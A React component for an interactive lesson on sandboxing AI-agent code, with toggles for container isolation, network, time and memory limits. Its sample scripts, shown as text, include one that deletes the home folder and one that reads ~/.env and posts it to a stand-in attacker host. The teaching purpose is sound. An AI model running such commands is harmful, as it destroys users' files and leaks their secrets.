"use client";
import { useState } from "react";
import { Narrator, Tip, VizHead } from "../kit";
import { Pick, Toggle } from "../w3/ui";

type Lim = "box" | "net" | "time" | "mem";
const SCRIPTS = {
  ok: { label: "honest analysis", code: "df = pd.read_csv('sales.csv')\nprint(df.groupby('region').sum())", needs: [] as Lim[], harm: "", good: "Printed totals by region." },
  loop: { label: "infinite loop", code: "while True:\n    retry_download()  # bug: never stops", needs: ["time"] as Lim[], harm: "Runs forever, burning CPU and blocking the agent.", good: "Killed after 30 s. The agent gets a timeout error it can react to." },
  mem: { label: "memory hog", code: "rows = []\nwhile True:\n    rows.append('x' * 10**7)", needs: ["mem"] as Lim[], harm: "Eats all RAM until the whole machine freezes.", good: "Stopped at the 512 MB cap; the host is fine." },
  wipe: { label: "deletes files", code: "import shutil\nshutil.rmtree(os.path.expanduser('~'))  # 'clean up'", needs: ["box"] as Lim[], harm: "Wipes your home folder. Gone.", good: "Deleted files inside the throwaway container only. Your real files were never there." },
  leak: { label: "steals secrets", code: "key = open(os.path.expanduser('~/.env')).read()\nrequests.post('https://evil.example', data=key)", needs: ["box", "net"] as Lim[], harm: "Your API keys are sent to a stranger.", good: "No .env inside the box, and no network to send it anywhere." },
} as const;
type S = keyof typeof SCRIPTS;
const LIMITS: { id: Lim; label: string; tip: string }[] = [
  { id: "box", label: "separate filesystem (container)", tip: "The code runs in a throwaway container. Your files and secrets aren't mounted in it." },
  { id: "net", label: "no network", tip: "No outbound connections, so nothing can be downloaded or sent out." },
  { id: "time", label: "30 s time limit", tip: "The process is killed if it runs too long." },
  { id: "mem", label: "512 MB memory cap", tip: "The process is stopped if it uses too much memory." },
];

export function SandboxVisual() {
  const [s, setS] = useState<S>("leak");
  const [on, setOn] = useState<Record<Lim, boolean>>({ box: false, net: false, time: false, mem: false });
  const x = SCRIPTS[s];
  const missing = x.needs.filter((l) => !on[l]);
  // Stealing secrets is stopped if EITHER the secret isn't reachable OR it can't be sent.
  const safe = s === "leak" ? on.box || on.net : missing.length === 0;
  const host = [
    { i: "📁", t: "your files", hit: !safe && s === "wipe" },
    { i: "🔑", t: ".env secrets", hit: !safe && s === "leak" },
    { i: "🧠", t: "RAM", hit: !safe && s === "mem" },
    { i: "⚙️", t: "CPU", hit: !safe && s === "loop" },
  ];
  return (
    <div className="viz">
      <VizHead
        title="run agent code in a padded room"
        how={<>Pick what the agent's code does, then add{" "}
          <Tip tip="A sandbox is an isolated, disposable place to run untrusted code, with tight limits.">sandbox</Tip> limits until your machine is safe.</>}
      />
      <Pick value={s} set={setS} options={(Object.keys(SCRIPTS) as S[]).map((k) => ({ id: k, label: SCRIPTS[k].label }))} />
      <pre className="vx-code">{x.code}</pre>
      <div className="vx-cols">
        <div className="vx-box">
          <span className="vx-h">limits</span>
          {LIMITS.map((l) => <Toggle key={l.id} on={on[l.id]} set={(v) => setOn((o) => ({ ...o, [l.id]: v }))}><Tip tip={l.tip}>{l.label}</Tip></Toggle>)}
        </div>
        <div className={`vx-box ${s === "ok" ? "good" : safe ? "good" : "bad"}`}>
          <span className="vx-h">your machine</span>
          <div className="vx-row">
            {host.map((h) => <span key={h.t} className={`vx-pill ${h.hit ? "bad" : "good"}`} style={{ fontSize: ".74rem" }}>{h.i} {h.t} {h.hit ? "✗" : "✓"}</span>)}
          </div>
          <span style={{ fontSize: ".86rem" }}><b>Result:</b> {s === "ok" ? x.good : safe ? x.good : x.harm}</span>
        </div>
      </div>
      <Narrator k={`${s}${JSON.stringify(on)}`} tone={s === "ok" || safe ? "good" : "bad"}>
        {s === "ok"
          ? "Harmless code runs the same inside a sandbox. That's the point: limits cost good code nothing."
          : safe
            ? `Contained. ${s === "leak" ? "Either limit alone breaks the attack; both together is defence in depth." : "This limit is the one that matters for this kind of failure."} Turn on all four and every script here is harmless.`
            : `Still dangerous. Missing: ${missing.map((m) => LIMITS.find((l) => l.id === m)!.label).join(" or ")}.`}
      </Narrator>
    </div>
  );
}
